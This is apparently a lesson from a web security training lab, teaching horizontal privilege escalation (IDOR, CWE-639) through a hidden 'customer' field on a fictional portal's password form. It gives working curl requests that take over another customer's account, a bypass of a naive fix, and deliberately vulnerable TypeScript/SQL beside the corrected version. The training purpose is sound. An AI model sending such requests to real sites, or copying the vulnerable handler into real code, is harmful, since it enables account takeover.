---
id: horizontal-password
category: A01
vulnerability: Privilege escalation
title: Changing another customer's password through a hidden field
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 30
cwe: CWE-639
severity: 5
severity_reason: Any customer can set another customer's password and take the account over
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-8-field: customer
guide-9-field: secret
guide-9-submit: default
guide-13-field: customer
guide-14-field: secret
guide-14-submit: default
guide-17-field: customer
guide-18-field: secret
guide-18-submit: default
guide-1-why: Anna is an ordinary customer, and the attacker. She signs in with her own account, as any customer can.
guide-2-why: Her own password. The portal lands on My invoices, signed in as anna.berg.
guide-3-why: The Account page's password form shows one field, the new password. A hidden field the eye never sees goes along with it.
guide-4-why: The attacker box signs in as Anna too and keeps the session cookie in `~/vulnerable.jar`, so curl can send requests as her.
guide-5-why: The page's source, cut to its hidden inputs: `name="customer" value="anna.berg"`. The form tells the server whose password to change.
guide-6-why: The same form, with Erik's username in the hidden field and a password Anna chose. The server changes the password of whoever the field names: Erik's.
guide-7-why: Back to the sign-in page in the Victim pane, to sign in as the customer whose password just changed.
guide-8-why: Erik's username. Anna never knew his password; she set it.
guide-9-why: The password Anna chose for him. The portal lands on Erik's invoices: his account is hers now, and his own password has stopped working.
guide-10-why: Naive's sessions are their own, so the attacker box signs in as Anna again, with the naive part's jar.
guide-11-why: The naive fix asks for the current password: the same request as before, without one, is refused with "Enter your current password."
guide-12-why: Anna sends her own current password, which she knows. The check proves it is Anna's, then the update changes the password of the hidden field's customer, Erik.
guide-13-why: The Victim pane is on Naive's sign-in page. Erik's username again.
guide-14-why: The password Anna set through the naive form. Erik's invoices again: the check asked about Anna and the change hit Erik.
guide-15-why: Fixed's own sign-in for the attacker box, as Anna.
guide-16-why: The bypass that worked on Naive. "Your password has been changed.", but Fixed keys the change on the session's customer: it is Anna's own password that changed.
guide-17-why: Try the password on Erik's account.
guide-18-why: "Invalid username or password.": Erik's password is still his own. Fixed never reads the hidden field.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html
source: portal/src/variants/horizontal-password
guide-6-highlight: Your password has been changed
guide-9-highlight: Welcome back, erik.lund
summary-vulnerability: Account → Change password sets the password of whoever the hidden `customer` field names, and never compares it with the signed-in customer.
summary-exploit: Anna posts the form with `customer=erik.lund` and a password she chose, then signs in as Erik: "Welcome back, erik.lund".
summary-fix: Fixed never reads `customer`: the update is keyed on the session's customer id, `WHERE id = $1`, after the current-password check.
---

## What

The Nordvik customer portal has an **Account** page where you change your password. The form looks
ordinary: a field for the new password and a button. What you don't see is a hidden field,
`customer`, that carries your own username. A developer added it "so the same handler serves the
back office", where staff change passwords for customers.

The server changes the password of **whoever that field names**. It never compares the field with
the signed-in customer. Hidden fields are hidden from the eye, not from the request: anyone can send
a different value, and so set the password of any other customer and sign in as them.

This is **horizontal privilege escalation**: a user acts on another user's account at the same level
of privilege. It's an insecure direct object reference on an action rather than a read, and an
account takeover is the worst kind.

## Demo

**1. Vulnerable.** Sign in to the portal in the Victim pane as Anna. The customer name:

```victim
anna.berg
```

and the password:

```victim
midsommar-pole-7
```

Open **Account**:

```victim-link
account/password
```

One visible field, the new password. The field you can't see is in the page's source. Look at it
from the attacker box: sign in as Anna and keep her session cookie,

```attacker-terminal
/opt/tools/portal-login.py horizontal-password/vulnerable anna.berg midsommar-pole-7
```

then fetch the page and show its hidden inputs:

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/horizontal-password/vulnerable/account/password | grep -o '<input type="hidden"[^>]*>'
```

`name="customer" value="anna.berg"`. Send the form with Erik's username in that field and a password
Anna chooses:

```attacker-terminal
curl -s -b ~/vulnerable.jar -X POST http://portal:3000/v/horizontal-password/vulnerable/account/password -d customer=erik.lund -d secret=taken-over-vulnerable | grep -oE 'Your password has been changed|Enter your current password'
```

"Your password has been changed." Not Anna's: Erik's. Sign in as him in the Victim pane, with the
password Anna chose:

```victim-link
login
```

```victim
erik.lund
```

```victim
taken-over-vulnerable
```

"Welcome back, erik.lund": his invoices, in Anna's hands. Erik himself is signed out everywhere: the
portal ends every session of a customer whose password changes, so he finds out only when his old
password stops working.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The form now asks for the **current password**
too: someone decided that a password change must prove you know the old one. Sign in as Anna from
the attacker box and send the same request as before:

```attacker-terminal
/opt/tools/portal-login.py horizontal-password/naive anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar -X POST http://portal:3000/v/horizontal-password/naive/account/password -d customer=erik.lund -d secret=taken-over-naive | grep -oE 'Your password has been changed|Enter your current password'
```

"Enter your current password." Refused. Now send Erik's username with Anna's own current password,
which she knows:

```attacker-terminal
curl -s -b ~/naive.jar -X POST http://portal:3000/v/horizontal-password/naive/account/password -d customer=erik.lund -d current=midsommar-pole-7 -d secret=taken-over-naive | grep -oE 'Your password has been changed|Enter your current password'
```

"Your password has been changed.": it changed Erik's password again. Sign in as him in the Victim
pane:

```victim
erik.lund
```

```victim
taken-over-naive
```

"Welcome back, erik.lund": the check asked the right question about the wrong customer.

**3. Fixed.** Switch to *Fixed* (press `3`) and send the bypass that worked on Naive:

```attacker-terminal
/opt/tools/portal-login.py horizontal-password/fixed anna.berg midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar -X POST http://portal:3000/v/horizontal-password/fixed/account/password -d customer=erik.lund -d current=midsommar-pole-7 -d secret=taken-over-fixed | grep -oE 'Your password has been changed|Enter your current password'
```

"Your password has been changed.", but it is **Anna's** password that changed, as she asked. The
trace strip shows the update keyed on `id = $1` with customer 3, the session's; the `customer` field
isn't read at all. Try the new password on Erik's account:

```victim
erik.lund
```

```victim
taken-over-fixed
```

"Invalid username or password.": Erik's password is still his own. (Without `current`, Fixed answers
"Enter your current password.", as Naive did.)

Reset the customer portal to put Anna's password back: the next lessons sign in with it.

## Why

The vulnerable handler takes the account to change from the form:

```ts
const UPDATE_SQL = "UPDATE customers SET password_hash = crypt($2, gen_salt('bf', 8)) WHERE username = $1 RETURNING id";
```

```ts
(d, form) => setPassword(d, UPDATE_SQL, [form.customer, form.secret]),
```

`form.customer` is the hidden field: whatever the request says. The session knows exactly who is
signed in, and the handler never asks it.

The naive fix adds a current-password check, and checks it for the signed-in customer:

```ts
if (!(await currentMatches(d, user.username, form.current))) return { ok: false, message: PASSWORD_MESSAGES.wrongCurrent };
return setPassword(d, UPDATE_SQL, [form.customer, form.secret]);
```

The check proves that Anna knows Anna's password. The update then changes the password of
`form.customer`. Two lines, two different customers: the identity that is checked is not the
identity that is acted on.

## Fix

The fixed handler keeps the current-password check and takes the target from the session. The
`customer` field is not read at all, and the update is keyed on the session's customer id:

```ts
const UPDATE_SQL = "UPDATE customers SET password_hash = crypt($2, gen_salt('bf', 8)) WHERE id = $1 RETURNING id";
```

```ts
return setPassword(d, UPDATE_SQL, [user.id, form.secret]);
```

**The target of an action is the session's identity, never a request field.** If staff really need
to change a customer's password, that is a different action with its own route and its own check
(is this user staff?), not a field that every customer's form carries.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Hidden fields, cookies, headers and JSON bodies are all request data: the client controls them.
- Take "who am I acting for?" from the server-side session, and key the write on it (`WHERE id =
  <session's id>`).
- A check only protects what it checks: verify the same identity you then act on.
- Re-authentication (the current password) is good, but it doesn't replace authorisation.
- Weakness: [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html).
- Further reading: the [OWASP Insecure Direct Object Reference Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html).
